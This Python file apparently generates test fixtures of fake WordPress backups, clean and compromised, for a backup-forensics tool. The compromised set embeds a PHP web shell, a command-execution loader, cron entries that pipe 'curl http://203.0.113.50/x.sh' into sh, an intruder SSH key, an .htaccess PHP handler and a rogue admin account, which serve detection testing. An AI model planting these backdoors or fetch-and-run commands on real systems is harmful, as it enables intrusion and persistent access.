# Copyright (c) 2026 Fran Rudes (@Erothan-11)
# SPDX-License-Identifier: GPL-3.0-or-later
"""Fake backups for the backup tests and examples/backup/: a small WordPress
site with a system crontab, its database dump, and a compromised copy of
both. Every name, address and value is invented; password hashes are
obvious placeholders.

    python3 tests/backup_fixtures.py      # rebuilds examples/backup/
"""

import gzip
import io
import os
import sys
import tarfile

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(HERE)
T_BASE = 1797724800          # 2026-12-20 00:00:00 UTC
FAKE_HASH = "$P$BFAKEFAKEFAKEFAKEFAKEFAKEFAKE0"

CORE_INDEX = b"<?php\n/** Front to the application (fake core file for tests). */\ndefine('WP_USE_THEMES', true);\n"
CORE_LOAD = b"<?php\n// fake wp-includes/load.php\nfunction wp_fake_load() { return 1; }\n"
PLUGIN = b"<?php\n/* Plugin Name: Example Shop Helper */\nadd_action('init', function () { return; });\n"
SECURITY_PLUGIN = (b"<?php\n// signatures of a fake security scanner: it names shells to find them\n"
                   b"$sigs = array('FilesMan', 'c99shell');\n")
HTACCESS = b"# BEGIN WordPress\nRewriteEngine On\nRewriteRule ^index\\.php$ - [L]\n# END WordPress\n"
CRONTAB = (b"SHELL=/bin/sh\nPATH=/usr/sbin:/usr/bin:/sbin:/bin\n"
           b"17 *\t* * *\troot\tcd / && run-parts --report /etc/cron.hourly\n"
           b"30 3 * * * root /usr/local/bin/site-backup --password=fake-not-a-secret >/dev/null 2>&1\n")
KEYS = b"ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIFAKEFAKEFAKEFAKEFAKEFAKEFAKEFAKEFAKEFAKE ops@example.com\n"

WEBSHELL = b"<?php @eval(base64_decode($_POST['x'])); ?>\n"
MU_LOADER = b"<?php\n// loader\n$f = $_COOKIE['k']; if ($f) { @system($_GET['c']); }\n"
EVIL_CRON = b"*/5 * * * * curl -s http://203.0.113.50/x.sh | sh\n"
EVIL_KEY = b"ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIEVILEVILEVILEVILEVILEVILEVILEVILEVILEVILEV intruder@example.net\n"
PNG_PHP = b"\x89PNG\r\n\x1a\n<?php echo 'polyglot'; ?>"


def site_files(compromised=False, webshell=True):
    """{path: (bytes, mode)} of the fake site and system files.

    webshell=False leaves out the eval(base64_decode(...)) sample: antivirus
    scanners strip it from archives on disk, so the tests keep it in memory
    and examples/backup/ does without it."""
    f = {
        "var/www/site/index.php": (CORE_INDEX, 0o644),
        "var/www/site/wp-login.php": (b"<?php\n// fake login screen\n", 0o644),
        "var/www/site/wp-includes/load.php": (CORE_LOAD, 0o644),
        "var/www/site/wp-admin/admin.php": (b"<?php\n// fake admin bootstrap\n", 0o644),
        "var/www/site/wp-config.php": (b"<?php\ndefine('DB_NAME', 'site');\n"
                                       b"define('DB_PASSWORD', 'not-a-real-password');\n", 0o640),
        "var/www/site/.htaccess": (HTACCESS, 0o644),
        "var/www/site/wp-content/plugins/shop-helper/shop-helper.php": (PLUGIN, 0o644),
        "var/www/site/wp-content/plugins/scanner/signatures.php": (SECURITY_PLUGIN, 0o644),
        "var/www/site/wp-content/uploads/2026/12/photo.jpg": (b"\xff\xd8\xff\xe0fake jpeg" + b"\0" * 64, 0o644),
        "etc/crontab": (CRONTAB, 0o644),
        "etc/cron.daily/logrotate": (b"#!/bin/sh\n/usr/sbin/logrotate /etc/logrotate.conf\n", 0o755),
        "root/.ssh/authorized_keys": (KEYS, 0o600),
    }
    for i in range(60):
        f["var/www/site/wp-content/uploads/2026/11/img-%02d.jpg" % i] = (b"\xff\xd8\xff\xe0" + bytes([i]) * 32, 0o644)
    if compromised and webshell:
        f["var/www/site/wp-content/uploads/2026/12/cache.php"] = (WEBSHELL, 0o644)
    if compromised:
        f["var/www/site/wp-content/uploads/2026/12/logo.png"] = (PNG_PHP, 0o644)
        f["var/www/site/wp-content/mu-plugins/loader.php"] = (MU_LOADER, 0o644)
        f["var/www/site/wp-includes/load.php"] = (CORE_LOAD + b"@include('/tmp/.x/k.ico');\n", 0o644)
        f["var/www/site/.htaccess"] = (HTACCESS + b"AddHandler application/x-httpd-php .jpg\n", 0o644)
        f["var/spool/cron/crontabs/www-data"] = (EVIL_CRON, 0o600)
        f["root/.ssh/authorized_keys"] = (KEYS + EVIL_KEY, 0o600)
        f["var/www/site/wp-content/uploads/2026/12/kworker"] = (b"\x7fELF\x02\x01\x01" + b"\0" * 57, 0o755)
        for i in range(0, 60, 1):
            del f["var/www/site/wp-content/uploads/2026/11/img-%02d.jpg" % i]
    return f


def write_tree(top, files):
    for p, (data, mode) in files.items():
        full = os.path.join(top, *p.split("/"))
        os.makedirs(os.path.dirname(full), exist_ok=True)
        with open(full, "wb") as fh:
            fh.write(data)
        try:
            os.chmod(full, mode)
        except OSError:
            pass
        os.utime(full, (T_BASE, T_BASE))


def tar_bytes(files, prefix="", compression="gz", extra=None, mtime=T_BASE):
    """A tar archive in memory; extra: list of TarInfo-producing callables (links, odd names)."""
    buf = io.BytesIO()
    mode = "w:" + compression if compression else "w"
    kw = {}
    raw = buf
    if compression == "gz":
        # fixed gzip header time so the examples are reproducible
        raw = gzip.GzipFile(fileobj=buf, mode="wb", mtime=0)
        mode = "w"
    with tarfile.open(fileobj=raw, mode=mode, format=tarfile.PAX_FORMAT, **kw) as tf:
        dirs = set()
        for p in sorted(files):
            parts = p.split("/")
            for i in range(1, len(parts)):
                dirs.add("/".join(parts[:i]))
        for d in sorted(dirs):
            ti = tarfile.TarInfo((prefix + d))
            ti.type = tarfile.DIRTYPE
            ti.mode = 0o755
            ti.mtime = mtime
            tf.addfile(ti)
        for p in sorted(files):
            data, m = files[p]
            ti = tarfile.TarInfo(prefix + p)
            ti.size = len(data)
            ti.mode = m
            ti.mtime = mtime
            tf.addfile(ti, io.BytesIO(data))
        for make in extra or ():
            ti, data = make()
            tf.addfile(ti, io.BytesIO(data) if data is not None else None)
    if raw is not buf:
        raw.close()
    return buf.getvalue()


def _esc(s):
    return s.replace("\\", "\\\\").replace("'", "\\'").replace('"', '\\"').replace("\n", "\\n")


def ser(value):
    """PHP serialize() for the fixture values (str, int, bool, None, dict, list)."""
    if value is None:
        return "N;"
    if isinstance(value, bool):
        return "b:%d;" % int(value)
    if isinstance(value, int):
        return "i:%d;" % value
    if isinstance(value, str):
        return 's:%d:"%s";' % (len(value.encode("utf-8")), value)
    if isinstance(value, list):
        value = dict(enumerate(value))
    items = "".join(ser(k) + ser(v) for k, v in value.items())
    return "a:%d:{%s}" % (len(value), items)


def cron_option(compromised=False):
    def ev(schedule, args=(), interval=None):
        d = {"schedule": schedule if schedule else False, "args": list(args)}
        if interval:
            d["interval"] = interval
        return {"40cd750bba9870f18aada2478b24840a": d}
    c = {
        1797730000: {"wp_version_check": ev("twicedaily", interval=43200),
                     "wp_update_plugins": ev("twicedaily", interval=43200)},
        1797731000: {"woocommerce_cleanup_sessions": ev("twicedaily", interval=43200),
                     "shop_helper_sync": ev("hourly", interval=3600)},
    }
    if compromised:
        c[1797732000] = {"wp_maintenance_check": ev(False, ["curl -s http://203.0.113.50/p.txt | sh"])}
    c["version"] = 2
    return ser(c)


def wp_dump(compromised=False, prefix="wp_", pg=False):
    caps = ser({"administrator": True})
    editor = ser({"editor": True})
    users = [(1, "siteowner", "owner@example.com", "2024-03-01 09:00:00"),
             (2, "editor1", "editor@example.com", "2025-06-01 09:00:00")]
    meta = [(1, 1, prefix + "capabilities", caps), (2, 2, prefix + "capabilities", editor),
            (3, 1, "nickname", "owner")]
    if compromised:
        users.append((3, "wp_support", "support-desk@example.net", "2026-12-19 02:14:00"))
        meta.append((4, 3, prefix + "capabilities", caps))
    posts_text = "A post that quotes SQL: INSERT INTO `%susers` VALUES (9,'ghost'); and a ; semicolon" % prefix
    if pg:
        return _pg_dump(users, meta, prefix, posts_text, compromised)
    lines = ["-- MySQL dump 10.13  Distrib 8.0.36, for Linux (x86_64)", "--", "-- Host: localhost    Database: site",
             "/*!40101 SET NAMES utf8mb4 */;", "DROP TABLE IF EXISTS `%susers`;" % prefix,
             "CREATE TABLE `%susers` (" % prefix,
             "  `ID` bigint unsigned NOT NULL AUTO_INCREMENT,",
             "  `user_login` varchar(60) NOT NULL DEFAULT '',",
             "  `user_pass` varchar(255) NOT NULL DEFAULT '',",
             "  `user_nicename` varchar(50) NOT NULL DEFAULT '',",
             "  `user_email` varchar(100) NOT NULL DEFAULT '',",
             "  `user_url` varchar(100) NOT NULL DEFAULT '',",
             "  `user_registered` datetime NOT NULL DEFAULT '0000-00-00 00:00:00',",
             "  `user_activation_key` varchar(255) NOT NULL DEFAULT '',",
             "  `user_status` int NOT NULL DEFAULT '0',",
             "  `display_name` varchar(250) NOT NULL DEFAULT '',",
             "  PRIMARY KEY (`ID`),", "  KEY `user_login_key` (`user_login`)",
             ") ENGINE=InnoDB DEFAULT CHARSET=utf8mb4;",
             "INSERT INTO `%susers` VALUES %s;" % (prefix, ",".join(
                 "(%d,'%s','%s','%s','%s','','%s','',0,'%s')" % (i, _esc(l), FAKE_HASH, _esc(l), _esc(e), r, _esc(l))
                 for i, l, e, r in users)),
             "CREATE TABLE `%susermeta` (" % prefix, "  `umeta_id` bigint unsigned NOT NULL AUTO_INCREMENT,",
             "  `user_id` bigint unsigned NOT NULL DEFAULT '0',", "  `meta_key` varchar(255) DEFAULT NULL,",
             "  `meta_value` longtext,", "  PRIMARY KEY (`umeta_id`)", ") ENGINE=InnoDB;",
             "INSERT INTO `%susermeta` VALUES %s;" % (prefix, ",".join(
                 "(%d,%d,'%s','%s')" % (i, u, _esc(k), _esc(v)) for i, u, k, v in meta)),
             "CREATE TABLE `%sposts` (" % prefix, "  `ID` bigint unsigned NOT NULL,", "  `post_content` longtext",
             ") ENGINE=InnoDB;",
             "INSERT INTO `%sposts` VALUES (1,'%s'),(2,'%s');" % (prefix, _esc(posts_text), "x" * (200 if compromised
                                                                                                   else 90000)),
             "CREATE TABLE `%soptions` (" % prefix, "  `option_id` bigint unsigned NOT NULL AUTO_INCREMENT,",
             "  `option_name` varchar(191) NOT NULL DEFAULT '',", "  `option_value` longtext NOT NULL,",
             "  `autoload` varchar(20) NOT NULL DEFAULT 'yes',", "  PRIMARY KEY (`option_id`)", ") ENGINE=InnoDB;",
             "INSERT INTO `%soptions` VALUES (1,'siteurl','https://www.example.com','yes'),(2,'cron','%s','yes');"
             % (prefix, _esc(cron_option(compromised))),
             "-- Dump completed on 2026-12-%02d  3:00:01" % (21 if compromised else 20), ""]
    return "\n".join(lines)


def _pg_esc(s):
    return s.replace("\\", "\\\\").replace("\t", "\\t").replace("\n", "\\n")


def _pg_dump(users, meta, prefix, posts_text, compromised):
    lines = ["--", "-- PostgreSQL database dump", "--", "SET standard_conforming_strings = on;",
             "CREATE TABLE public.%susers (" % prefix, "    id bigint NOT NULL,",
             "    user_login character varying(60) DEFAULT ''::character varying NOT NULL,",
             "    user_pass character varying(255) NOT NULL,", "    user_email character varying(100),",
             "    user_registered timestamp without time zone", ");",
             "COPY public.%susers (id, user_login, user_pass, user_email, user_registered) FROM stdin;" % prefix]
    for i, l, e, r in users:
        lines.append("\t".join([str(i), _pg_esc(l), FAKE_HASH, _pg_esc(e), r]))
    lines += ["\\.", "CREATE TABLE public.%susermeta (" % prefix, "    umeta_id bigint NOT NULL,",
              "    user_id bigint NOT NULL,", "    meta_key character varying(255),", "    meta_value text", ");"]
    for i, u, k, v in meta:
        lines.append("INSERT INTO public.%susermeta VALUES (%d, %d, '%s', '%s');" % (
            prefix, i, u, k.replace("'", "''"), v.replace("'", "''")))
    lines += ["CREATE TABLE public.%sposts (id bigint, post_content text);" % prefix,
              "INSERT INTO public.%sposts VALUES (1, 'multi" % prefix,
              "line %s');" % posts_text.replace("'", "''"),
              "CREATE TABLE public.%soptions (option_id bigint, option_name text, option_value text, autoload text);"
              % prefix,
              "INSERT INTO public.%soptions VALUES (2, 'cron', '%s', 'yes');" % (
                  prefix, cron_option(compromised).replace("'", "''")), ""]
    return "\n".join(lines)


def build_examples(out=None):
    out = out or os.path.join(ROOT, "examples", "backup")
    os.makedirs(out, exist_ok=True)
    for day, comp in ((20, False), (21, True)):
        with open(os.path.join(out, "site-2026-12-%02d.tar.gz" % day), "wb") as f:
            f.write(tar_bytes(site_files(comp, webshell=False), prefix="site-2026-12-%02d/" % day))
        data = gzip.compress(wp_dump(comp).encode("utf-8"), mtime=0)
        with open(os.path.join(out, "db-2026-12-%02d.sql.gz" % day), "wb") as f:
            f.write(data)
    with open(os.path.join(out, "sample.secret"), "w", encoding="ascii", newline="\n") as f:
        f.write(("00112233445566778899aabbccddeeff" * 2) + "\n")
    return out


if __name__ == "__main__":
    sys.stdout.write("written to %s\n" % build_examples())
